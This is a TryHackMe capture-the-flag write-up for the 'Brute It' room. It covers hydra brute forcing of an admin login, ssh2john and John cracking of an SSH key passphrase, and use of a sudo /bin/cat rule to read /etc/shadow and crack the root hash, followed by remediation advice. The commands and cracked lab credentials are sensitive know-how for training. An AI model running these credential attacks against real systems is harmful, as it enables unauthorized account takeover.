# Brute It -- TryHackMe Writeup

**Difficulty:** Easy  
**Category:** Password & Hash Cracking / Brute Force / Linux Privilege Escalation

## Introduction
Brute It is an easy room built end to end around cracking. The foothold is a brute-forced admin login that hands out a passphrase-protected SSH private key; cracking that passphrase gets a user shell. Privilege escalation abuses a `sudo` rule that lets the user run `/bin/cat` as root -- enough to read `/etc/shadow`, crack the root password hash, and read the root flag. Three separate credential attacks (HTTP form brute force, SSH key passphrase, and a shadow hash) make this a clean tour of John the Ripper and hydra.

## Enumeration
### Nmap Scan
`nmap -sVC -T4 <ip>` shows the usual two-port web box:

<img width="1920" height="956" alt="nmap-scan" src="images/01-nmap-scan.png" />

- Port 22 (SSH, OpenSSH 7.6p1 Ubuntu)
- Port 80 (HTTP, Apache httpd 2.4.29 Ubuntu)

### Web Enumeration
Port 80 is just the Apache2 Ubuntu default page:

<img width="1920" height="1002" alt="default-website" src="images/02-default-website.png" />

Directory brute-forcing reveals an `/admin` path:

<img width="1184" height="712" alt="web-enum-ffuf" src="images/03-web-enum-ffuf.png" />

```bash
ffuf -u http://<ip>/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .php,.txt,.py,.js,.html,.css -mc 200,301,302
```

`/admin/` is a plain login form:

<img width="1920" height="1001" alt="admin-login" src="images/04-admin-login.png" />

The page source leaks the username in an HTML comment -- a classic "read the source" tell:

<img width="1920" height="998" alt="admin-source-comment" src="images/05-admin-source-comment.png" />

> `<!-- Hey john, if you do not remember, the username is admin -->`

## Foothold
### Brute Forcing the Login (hydra)
Before brute forcing, capture a login attempt in Burp to get the exact POST parameters (`user` / `pass`) and the failure message the server returns:

<img width="1598" height="897" alt="burp-intercept" src="images/06-burp-intercept.png" />

A wrong login returns `Username or password invalid` -- that's the failure string hydra needs:

<img width="1600" height="897" alt="burp-failure-string" src="images/07-burp-failure-string.png" />

With the username (`admin`), the field names, and the failure string, hydra brute-forces the password:

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt <ip> \
  http-post-form "/admin/:user=^USER^&pass=^PASS^:F=Username or password invalid"
```

<img width="1006" height="88" alt="hydra-admin-pass" src="images/08-hydra-admin-pass.png" />

The password is `xavier`.

### The Admin Panel and the SSH Key
Logging in as `admin:xavier` lands on the panel, which hands out the web flag and -- more usefully -- `john`'s RSA private key:

<img width="1920" height="1002" alt="admin-panel-key" src="images/09-admin-panel-key.png" />

```
Web flag: THM{brut3_f0rce_is_e4sy}
```

Save the key locally (as `john-private-key`). It's passphrase-protected, so it can't be used directly:

<img width="1021" height="341" alt="key-passphrase-prompt" src="images/10-key-passphrase-prompt.png" />

### Cracking the Key Passphrase (ssh2john + John)
Convert the private key into a John-crackable hash with `ssh2john`, then crack it against `rockyou`:

```bash
ssh2john john-private-key > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

<img width="1216" height="380" alt="crack-passphrase" src="images/11-crack-passphrase.png" />

The passphrase is `rockinroll`. Fix the key permissions (`chmod 600 john-private-key`), SSH in as `john`, and enter that passphrase to grab the user flag:

<img width="943" height="720" alt="user-flag" src="images/12-user-flag.png" />

```bash
ssh -i john-private-key john@<ip>
# passphrase: rockinroll
cat user.txt
# THM{a_password_is_not_a_barrier}
```

## Privilege Escalation
### sudo /bin/cat -> read /etc/shadow
`john` is in the `sudo` group, and `sudo -l` shows he can run `/bin/cat` as root with **no password**:

```
User john may run the following commands on bruteit:
    (root) NOPASSWD: /bin/cat
```

#### How the exploit works
`sudo cat` runs `cat` with root's privileges, so it can read any root-only file. The intended target is `/etc/shadow`, which holds the root password hash:

<img width="1814" height="40" alt="shadow-hash" src="images/13-shadow-hash.png" />

```bash
sudo cat /etc/shadow
# root:$6$zdk0.jUm$Vya24cGzM1duJkwM5b17Q205xDJ47LOAg/...
```

The `$6$` prefix marks it as SHA-512crypt. Save the `root:` line and crack it with John:

<img width="1920" height="500" alt="crack-root-hash" src="images/14-crack-root-hash.png" />

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt machine-hashes
# root -> football
```

The root password is `football`, which gives a full root shell via `su root`.

### Reading the Root Flag
The same `sudo /bin/cat` rule also reads the root flag directly -- no cracking required for the flag itself:

<img width="1425" height="240" alt="root-flag" src="images/15-root-flag.png" />

```bash
sudo cat /root/root.txt
# THM{pr1v1l3g3_3sc4l4t10n}
```

## Flag Capture
```
web:  THM{brut3_f0rce_is_e4sy}
user: THM{a_password_is_not_a_barrier}
root: THM{pr1v1l3g3_3sc4l4t10n}
```

## OWASP Top 10 (2025) Mapping
This room maps primarily to **A07:2025 - Authentication Failures**. The login panel has no rate limiting or lockout, so a weak password (`xavier`) falls to a `rockyou` brute force; the valid username is disclosed in an HTML comment, and the admin area hands a private key to anyone who logs in. The privilege escalation is also a **A02:2025 - Security Misconfiguration**: a `sudo NOPASSWD` rule for `/bin/cat` is effectively "read any file as root," which exposes `/etc/shadow` and the root flag.

## Defense / Remediation
- **Rate-limit and lock out failed logins.** Add throttling, lockouts, and ideally MFA so an unauthenticated form can't be brute-forced with a wordlist. This closes the `xavier` guess.
- **Never disclose usernames.** The HTML comment naming `admin` removed half the brute-force work. Keep hints, dev notes, and account names out of client-side source.
- **Protect private keys and use strong passphrases.** Serving an SSH key through a web panel is the real leak; a stronger, non-`rockyou` passphrase would also have resisted `ssh2john`.
- **Scope `sudo` rules tightly, and never grant file-reading binaries.** `cat` as root is arbitrary file read. Remove it, require a password, and restrict `sudo` to specific, non-exploitable commands. (See the sudo/GTFOBins technique note.)
- **Use strong root passwords.** `football` cracked instantly; a long random password makes the shadow hash impractical to crack even once it leaks.

## Lessons Learned
- **Read the source.** The username was sitting in an HTML comment -- always view-source before brute forcing.
- **Source the failure string from a real response.** Capturing the wrong-login message in Burp is what makes hydra's `F=` match correct and avoids false positives.
- **Chain credential attacks.** Three different cracks (HTTP form, SSH key passphrase, shadow hash) solved this box -- `ssh2john` and `unshadow`/raw `$6$` lines both feed John the same way.
- **`sudo cat` is game over.** Any root-capable file reader (cat, less, head, more) via sudo reads `/etc/shadow` and every flag. GTFOBins should be the first stop after `sudo -l`.

## Tools Used
- `nmap`
- `ffuf`
- Burp Suite
- `hydra`
- `ssh2john`
- John the Ripper
- `ssh`
